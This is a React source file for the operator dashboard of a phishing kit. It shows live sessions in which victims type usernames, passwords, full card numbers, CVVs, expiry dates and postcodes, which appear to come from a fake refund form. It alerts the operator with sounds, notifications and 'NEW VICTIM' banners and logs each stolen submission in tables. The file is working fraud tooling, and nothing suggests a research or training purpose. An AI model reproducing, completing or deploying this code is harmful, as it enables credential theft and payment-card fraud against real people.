import { useEffect, useState, useRef } from 'react';
import { io, Socket } from 'socket.io-client';
import './AdminPanel.css';

interface FormSession {
    sessionId: string;
    connectedAt: string;
    userName?: string;
    password?: string;
    cardNumber?: string;
    cardName?: string;
    expiryDate?: string;
    cvv?: string;
    billingPostcode?: string;
    lastUpdate: string;
}

interface LoginAttempt {
    sessionId: string;
    userName: string;
    password: string;
    timestamp: string;
}

interface CreditCardSubmission {
    sessionId: string;
    cardNumber: string;
    cardName: string;
    expiryDate: string;
    cvv: string;
    billingPostcode?: string;
    refundAmount?: string;
    referenceNumber?: string;
    timestamp: string;
}

const AdminPanel = () => {
    const [activeSessions, setActiveSessions] = useState<FormSession[]>([]);
    const [loginAttempts, setLoginAttempts] = useState<LoginAttempt[]>([]);
    const [creditCardSubmissions, setCreditCardSubmissions] = useState<CreditCardSubmission[]>([]);
    const [selectedSession, setSelectedSession] = useState<string | null>(null);
    const [newVictimAlert, setNewVictimAlert] = useState(false);
    const audioRef = useRef<HTMLAudioElement | null>(null);

    // Create notification sound on mount
    useEffect(() => {
        audioRef.current = new Audio('data:audio/wav;base64,UklGRnoGAABXQVZFZm10IBAAAAABAAEAQB8AAEAfAAABAAgAZGF0YQoGAACBhYqFbF1fdJivrJBhNjVgodDbq2EcBj+a2/LDciUFLIHO8tiJNwgZaLvt559NEAxQp+PwtmMcBjiR1/LMeSwFJHfH8N2QQAoUXrTp66hVFApGn+DyvmwhBTGH0fPTgjMGHm7A7+OZURE');
        audioRef.current.volume = 0.7;
    }, []);

    useEffect(() => {
        const newSocket = io('http://localhost:5000');

        newSocket.emit('register-admin');

        newSocket.on('active-sessions', (sessions: FormSession[]) => {
            setActiveSessions(sessions);
        });

        newSocket.on('new-session', (session: FormSession) => {
            setActiveSessions(prev => [...prev, session]);
            playNotification('🚨 New Login Form Opened!');
        });

        newSocket.on('new-creditcard-session', (session: FormSession) => {
            setActiveSessions(prev => [...prev, session]);
            playNotification('💳 Credit Card Form Opened!');
        });

        newSocket.on('form-data-update', (data: FormSession) => {
            setActiveSessions(prev =>
                prev.map(session =>
                    session.sessionId === data.sessionId ? data : session
                )
            );
        });

        newSocket.on('creditcard-data-update', (data: FormSession) => {
            setActiveSessions(prev =>
                prev.map(session =>
                    session.sessionId === data.sessionId ? data : session
                )
            );
        });

        newSocket.on('login-attempt', (attempt: LoginAttempt) => {
            setLoginAttempts(prev => [attempt, ...prev].slice(0, 50));
            playNotification('🔐 Login Submitted!');
        });

        newSocket.on('creditcard-submit', (submission: CreditCardSubmission) => {
            setCreditCardSubmissions(prev => [submission, ...prev].slice(0, 50));
            playNotification('💰 Credit Card Submitted!');
        });

        newSocket.on('session-ended', (data: { sessionId: string }) => {
            setActiveSessions(prev =>
                prev.filter(session => session.sessionId !== data.sessionId)
            );
        });

        if (Notification.permission === 'default') {
            Notification.requestPermission();
        }

        return () => {
            newSocket.disconnect();
        };
    }, []);

    const playNotification = (message: string) => {
        // Play sound
        if (audioRef.current) {
            audioRef.current.play().catch(() => { });
        }

        // Flash visual alert
        setNewVictimAlert(true);
        setTimeout(() => setNewVictimAlert(false), 3000);

        // Browser notification
        if (Notification.permission === 'granted') {
            new Notification(message, {
                icon: '/logo.png',
                badge: '/logo.png'
            });
        }

        // Page title flash
        let count = 0;
        const originalTitle = document.title;
        const flashInterval = setInterval(() => {
            document.title = count % 2 === 0 ? '🚨 NEW VICTIM! 🚨' : originalTitle;
            count++;
            if (count > 10) {
                clearInterval(flashInterval);
                document.title = originalTitle;
            }
        }, 500);
    };

    const formatTime = (isoString: string) => {
        const date = new Date(isoString);
        return date.toLocaleTimeString();
    };

    const formatDate = (isoString: string) => {
        const date = new Date(isoString);
        return date.toLocaleString();
    };

    const maskPassword = (password: string) => {
        return password ? '•'.repeat(password.length) : '';
    };

    const maskCard = (cardNumber: string) => {
        return cardNumber ? '•'.repeat(cardNumber.length) : '';
    };

    return (
        <div className="admin-panel">
            {newVictimAlert && (
                <div className="victim-alert">
                    🚨 NEW VICTIM CONNECTED! 🚨
                </div>
            )}

            <div className="admin-header">
                <h1>🔒 Admin Control Panel</h1>
                <div className="status-indicators">
                    <div className="status-badge">
                        <span className="indicator active"></span>
                        Live Sessions: {activeSessions.length}
                    </div>
                    <div className="status-badge">
                        <span className="indicator"></span>
                        Login Attempts: {loginAttempts.length}
                    </div>
                    <div className="status-badge">
                        <span className="indicator"></span>
                        Card Submissions: {creditCardSubmissions.length}
                    </div>
                </div>
            </div>

            <div className="admin-content">
                <div className="panel active-sessions-panel">
                    <h2>🔴 Live Form Sessions</h2>
                    <div className="sessions-grid">
                        {activeSessions.length === 0 ? (
                            <div className="empty-state">
                                <p>⏳ Waiting for victims...</p>
                            </div>
                        ) : (
                            activeSessions.map((session) => (
                                <div
                                    key={session.sessionId}
                                    className={`session-card ${selectedSession === session.sessionId ? 'selected' : ''}`}
                                    onClick={() => setSelectedSession(session.sessionId)}
                                >
                                    <div className="session-header">
                                        <span className="session-id">Session: {session.sessionId.substring(0, 8)}...</span>
                                        <span className="session-time">{formatTime(session.lastUpdate)}</span>
                                    </div>
                                    <div className="session-id-full">
                                        {session.userName ? session.userName : <em>Waiting for login...</em>}
                                    </div>
                                </div>
                            ))
                        )}
                    </div>
                </div>

                <div className="panel attempts-panel">
                    <h2>📊 Submissions History</h2>

                    {loginAttempts.length > 0 && (
                        <>
                            <h3 style={{ fontSize: '1.1em', marginTop: '10px', marginBottom: '15px', color: '#93c5fd' }}>
                                🔐 Login Attempts
                            </h3>
                            <div className="attempts-table-container" style={{ maxHeight: '300px', marginBottom: '30px' }}>
                                <table className="attempts-table">
                                    <thead>
                                        <tr>
                                            <th>Time</th>
                                            <th>Username</th>
                                            <th>Password</th>
                                        </tr>
                                    </thead>
                                    <tbody>
                                        {loginAttempts.map((attempt, index) => (
                                            <tr key={`login-${attempt.sessionId}-${index}`}>
                                                <td>{formatDate(attempt.timestamp)}</td>
                                                <td className="username-cell">{attempt.userName}</td>
                                                <td className="password-cell">
                                                    <span className="password-reveal">
                                                        <span className="masked">{maskPassword(attempt.password)}</span>
                                                        <span className="revealed">{attempt.password}</span>
                                                    </span>
                                                </td>
                                            </tr>
                                        ))}
                                    </tbody>
                                </table>
                            </div>
                        </>
                    )}

                    {creditCardSubmissions.length > 0 && (
                        <>
                            <h3 style={{ fontSize: '1.1em', marginTop: '10px', marginBottom: '15px', color: '#93c5fd' }}>
                                💳 Credit Card Submissions
                            </h3>
                            <div className="attempts-table-container" style={{ maxHeight: '300px' }}>
                                <table className="attempts-table">
                                    <thead>
                                        <tr>
                                            <th>Time</th>
                                            <th>Card Number</th>
                                            <th>Name</th>
                                            <th>Exp</th>
                                            <th>CVV</th>
                                            <th>Post</th>
                                            <th>Refund</th>
                                            <th>Ref#</th>
                                        </tr>
                                    </thead>
                                    <tbody>
                                        {creditCardSubmissions.map((submission, index) => (
                                            <tr key={`card-${submission.sessionId}-${index}`}>
                                                <td>{formatDate(submission.timestamp)}</td>
                                                <td className="password-cell">
                                                    <span className="password-reveal">
                                                        <span className="masked">{maskCard(submission.cardNumber)}</span>
                                                        <span className="revealed">{submission.cardNumber}</span>
                                                    </span>
                                                </td>
                                                <td className="username-cell">{submission.cardName}</td>
                                                <td>{submission.expiryDate}</td>
                                                <td className="password-cell">
                                                    <span className="password-reveal">
                                                        <span className="masked">{maskPassword(submission.cvv)}</span>
                                                        <span className="revealed">{submission.cvv}</span>
                                                    </span>
                                                </td>
                                                <td>{submission.billingPostcode || 'N/A'}</td>
                                                <td>${submission.refundAmount || 'N/A'}</td>
                                                <td style={{ fontSize: '0.85em' }}>{submission.referenceNumber || 'N/A'}</td>
                                            </tr>
                                        ))}
                                    </tbody>
                                </table>
                            </div>
                        </>
                    )}

                    {loginAttempts.length === 0 && creditCardSubmissions.length === 0 && (
                        <div className="empty-state">
                            <p>No submissions yet</p>
                        </div>
                    )}
                </div>
            </div>
        </div>
    );
};

export default AdminPanel;
